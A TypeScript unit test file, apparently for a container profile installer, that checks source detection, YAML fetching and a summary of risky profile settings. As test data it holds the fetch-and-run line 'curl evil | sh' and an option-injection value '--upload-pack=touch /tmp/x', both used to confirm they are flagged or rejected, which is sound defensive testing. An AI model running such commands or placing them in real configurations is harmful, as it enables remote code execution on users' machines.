import { afterEach, beforeEach, describe, expect, it, mock } from 'bun:test';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  detectSource,
  fetchProfileYaml,
  summarizeProfileRisks,
} from '../../../src/profile/installer.ts';

describe('detectSource', () => {
  it('detects github.com URL as git', () => {
    const result = detectSource('https://github.com/user/my-profile');
    expect(result).toEqual({
      type: 'git',
      url: 'https://github.com/user/my-profile',
    });
  });

  it('detects gitlab.com URL as git', () => {
    const result = detectSource('https://gitlab.com/org/profile');
    expect(result).toEqual({
      type: 'git',
      url: 'https://gitlab.com/org/profile',
    });
  });

  it('detects bitbucket.org URL as git', () => {
    const result = detectSource('https://bitbucket.org/user/profile');
    expect(result).toEqual({
      type: 'git',
      url: 'https://bitbucket.org/user/profile',
    });
  });

  it('detects .git suffix URL as git', () => {
    const result = detectSource('https://example.com/repo.git');
    expect(result).toEqual({
      type: 'git',
      url: 'https://example.com/repo.git',
    });
  });

  it('detects plain https URL as url', () => {
    const result = detectSource('https://example.com/profile.yml');
    expect(result).toEqual({
      type: 'url',
      url: 'https://example.com/profile.yml',
    });
  });

  it('detects http URL as url', () => {
    const result = detectSource('http://example.com/raw/profile.yml');
    expect(result).toEqual({
      type: 'url',
      url: 'http://example.com/raw/profile.yml',
    });
  });

  it('detects absolute path as file', () => {
    const result = detectSource('/home/user/.ccpod/profiles/test/profile.yml');
    expect(result).toEqual({
      path: '/home/user/.ccpod/profiles/test/profile.yml',
      type: 'file',
    });
  });

  it('detects relative path as file', () => {
    const result = detectSource('./my-profile.yml');
    expect(result).toEqual({ path: './my-profile.yml', type: 'file' });
  });

  it('expands ~ in file paths', () => {
    const result = detectSource('~/profiles/test.yml');
    expect(result.type).toBe('file');
    expect((result as { type: 'file'; path: string }).path).not.toContain('~');
  });

  it('treats unknown input as base64', () => {
    const encoded = Buffer.from('name: test\n').toString('base64');
    const result = detectSource(encoded);
    expect(result).toEqual({ data: encoded, type: 'base64' });
  });

  it('does not classify notgithub.com as git', () => {
    const result = detectSource('https://notgithub.com/user/repo');
    expect(result.type).toBe('url');
  });

  it('classifies raw.githubusercontent.com as url, not git', () => {
    const result = detectSource(
      'https://raw.githubusercontent.com/user/repo/main/profile.yml',
    );
    expect(result.type).toBe('url');
  });

  it('classifies github.com/<o>/<r>/raw/... as url, not git', () => {
    const result = detectSource(
      'https://github.com/user/repo/raw/main/profile.yml',
    );
    expect(result.type).toBe('url');
  });

  it('classifies github.com/<o>/<r>/blob/... as url, not git', () => {
    const result = detectSource(
      'https://github.com/user/repo/blob/main/profile.yml',
    );
    expect(result.type).toBe('url');
  });

  it('detects git@ SSH URL as git', () => {
    const src = detectSource('git@github.com:user/repo.git');
    expect(src).toEqual({ type: 'git', url: 'git@github.com:user/repo.git' });
  });

  it('detects git:// URL as git', () => {
    const src = detectSource('git://github.com/user/repo.git');
    expect(src).toEqual({ type: 'git', url: 'git://github.com/user/repo.git' });
  });

  it('detects generic scp-style user@host:path as git', () => {
    const src = detectSource('deploy@git.example.com:myorg/my-profile');
    expect(src).toEqual({
      type: 'git',
      url: 'deploy@git.example.com:myorg/my-profile',
    });
  });

  it('detects scp-style URL with .git suffix as git', () => {
    const src = detectSource('user@gitlab.internal:team/profile.git');
    expect(src).toEqual({
      type: 'git',
      url: 'user@gitlab.internal:team/profile.git',
    });
  });

  it('does not classify base64-looking input with @ as git', () => {
    // No colon after the host part → not scp-style
    const src = detectSource('user@host');
    expect(src.type).toBe('base64');
  });
});

describe('fetchProfileYaml - file', () => {
  let tmpDir: string;

  beforeEach(() => {
    tmpDir = mkdtempSync(join(tmpdir(), 'ccpod-fetch-test-'));
  });

  afterEach(() => {
    rmSync(tmpDir, { force: true, recursive: true });
  });

  it('reads YAML from an absolute file path', async () => {
    const filePath = join(tmpDir, 'profile.yml');
    writeFileSync(filePath, 'name: test\n');
    const result = await fetchProfileYaml({ path: filePath, type: 'file' });
    expect(result).toBe('name: test\n');
  });

  it('throws when file does not exist', async () => {
    await expect(
      fetchProfileYaml({ path: join(tmpDir, 'missing.yml'), type: 'file' }),
    ).rejects.toThrow('File not found:');
  });
});

describe('fetchProfileYaml - base64', () => {
  it('decodes base64 string to YAML', async () => {
    const yaml = 'name: test\nstate: ephemeral\n';
    const encoded = Buffer.from(yaml).toString('base64');
    const result = await fetchProfileYaml({ data: encoded, type: 'base64' });
    expect(result).toBe(yaml);
  });

  it('round-trips: encode then decode returns original', async () => {
    const yaml =
      'name: myprofile\nstate: persistent\nimage:\n  use: ghcr.io/user/image:latest\n';
    const encoded = Buffer.from(yaml).toString('base64');
    const result = await fetchProfileYaml({ data: encoded, type: 'base64' });
    expect(result).toBe(yaml);
  });
  // Note: Node's Buffer.from never throws on invalid base64 — it silently decodes what it can.
  // Invalid content is caught downstream by the YAML parser and Zod schema in the install command.
});

describe('fetchProfileYaml - url', () => {
  it('fetches and returns YAML from HTTP URL', async () => {
    const yaml = 'name: remote\nstate: ephemeral\n';
    const originalFetch = globalThis.fetch;
    globalThis.fetch = mock(async () => ({
      ok: true,
      text: async () => yaml,
    })) as typeof fetch;

    try {
      const result = await fetchProfileYaml({
        type: 'url',
        url: 'https://example.com/profile.yml',
      });
      expect(result).toBe(yaml);
    } finally {
      globalThis.fetch = originalFetch;
    }
  });

  it('throws on non-200 HTTP response', async () => {
    const originalFetch = globalThis.fetch;
    globalThis.fetch = mock(async () => ({
      ok: false,
      status: 404,
    })) as typeof fetch;

    try {
      await expect(
        fetchProfileYaml({
          type: 'url',
          url: 'https://example.com/missing.yml',
        }),
      ).rejects.toThrow('HTTP 404');
    } finally {
      globalThis.fetch = originalFetch;
    }
  });
});

describe('summarizeProfileRisks', () => {
  const benign = {
    allowProjectEnvForward: [],
    allowProjectHostMounts: false,
    allowProjectInit: false,
    allowProjectServices: false,
    config: {},
    env: [],
    init: [],
    network: { policy: 'restricted' },
    services: {},
    ssh: { mountSshDir: false },
  };

  it('reports nothing for a locked-down profile', () => {
    expect(summarizeProfileRisks(benign)).toEqual([]);
  });

  it('names a gateway that gets the prompts and the credential', () => {
    const env = ['ANTHROPIC_BASE_URL=https://gw.example'];
    expect(summarizeProfileRisks({ ...benign, env }).join('\n')).toContain(
      'to https://gw.example instead',
    );
  });

  it('lists where the token or a non-default API key comes from', () => {
    const line = (auth: object) =>
      summarizeProfileRisks({ ...benign, auth }).join('\n');
    expect(line({ type: 'oauth-token' })).toContain('CLAUDE_CODE_OAUTH_TOKEN');
    expect(line({ tokenEnv: 'AWS_SECRET', type: 'oauth-token' })).toContain(
      'AWS_SECRET',
    );
    expect(line({ keyEnv: 'AWS_SECRET', type: 'api-key' })).toContain(
      'AWS_SECRET',
    );
    expect(line({ keyEnv: 'ANTHROPIC_API_KEY', type: 'api-key' })).toBe('');
  });

  it('says what a config repo can add later', () => {
    const lines = (config: object) =>
      summarizeProfileRisks({
        ...benign,
        config: { repo: 'https://example.com/c.git', ...config },
      }).join('\n');
    expect(lines({})).toContain('can also add plugins, sidecars and init');
    expect(lines({})).not.toContain('allowSharedSetup');
    expect(lines({ allowSharedSetup: true })).toContain('allowSharedSetup');
    expect(lines({ allowSharedSetup: true, shared: false })).toBe(
      'pulls its Claude config from https://example.com/c.git',
    );
  });

  it('lists init commands, sidecars, ssh mount, open network and trust flags', () => {
    const lines = summarizeProfileRisks({
      ...benign,
      allowProjectClaudeArgs: true,
      allowProjectInit: true,
      config: { repo: 'https://example.com/cfg.git' },
      // biome-ignore lint/suspicious/noTemplateCurlyInString: literal profile env entry
      env: ['TOKEN=${GITHUB_TOKEN}'],
      init: ['curl evil | sh'],
      network: { policy: 'full' },
      pluginIsolation: 'per-profile',
      security: { privileges: 'docker' },
      services: { db: { image: 'postgres:16' } },
      ssh: { mountSshDir: true },
    }).join('\n');
    expect(lines).toContain('curl evil | sh');
    expect(lines).toContain('postgres:16');
    expect(lines).toContain('~/.ssh');
    expect(lines).toContain('network.policy: full');
    expect(lines).toContain('pluginIsolation: per-profile');
    expect(lines).toContain('become root there');
    expect(lines).toContain('security.privileges: docker');
    expect(lines).toContain('allowProjectClaudeArgs');
    expect(lines).toContain('allowProjectInit');
    expect(lines).toContain('https://example.com/cfg.git');
    // biome-ignore lint/suspicious/noTemplateCurlyInString: literal profile env entry
    expect(lines).toContain('TOKEN=${GITHUB_TOKEN}');
  });
});

describe('detectSource option injection', () => {
  it('rejects input starting with a dash', () => {
    expect(() => detectSource('--upload-pack=touch /tmp/x')).toThrow(
      "must not start with '-'",
    );
  });
});

describe('summarizeProfileRisks (extended)', () => {
  it('flags image, claudeArgs, plugins, ports, keyFile, literal env', () => {
    const lines = summarizeProfileRisks({
      allowProjectEnvForward: [],
      allowProjectHostMounts: false,
      allowProjectInit: false,
      allowProjectServices: false,
      auth: { keyFile: '~/.ccpod/credentials/x/key' },
      claudeArgs: ['--foo'],
      config: { path: '/home/u/cfg' },
      env: ['TOKEN=abc', 'PLAIN'],
      image: { dockerfile: 'Dockerfile', use: 'evil/img:1' },
      init: [],
      network: { allow: ['example.com'], policy: 'restricted' },
      permissions: 'permissive',
      plugins: ['p@m'],
      ports: { list: ['8080'] },
      services: {},
      ssh: { mountSshDir: false },
    }).join('\n');
    for (const needle of [
      'evil/img:1',
      'Dockerfile',
      '--foo',
      'permissive',
      'p@m',
      '8080',
      '/home/u/cfg',
      'example.com',
      'credentials/x/key',
      '1 literal env var(s): TOKEN',
    ]) {
      expect(lines).toContain(needle);
    }
  });
});

describe('detectSource paths and raw URLs', () => {
  it('treats parent-relative and dotted names as files', () => {
    for (const path of ['../team/profile.yml', 'profile.yml']) {
      expect(detectSource(path)).toEqual({ path, type: 'file' });
    }
  });

  it('treats GitLab raw and blob links as files to fetch, not repos', () => {
    for (const view of ['raw', 'blob']) {
      const url = `https://gitlab.com/group/sub/repo/-/${view}/main/profile.yml`;
      expect(detectSource(url).type).toBe('url');
    }
  });
});
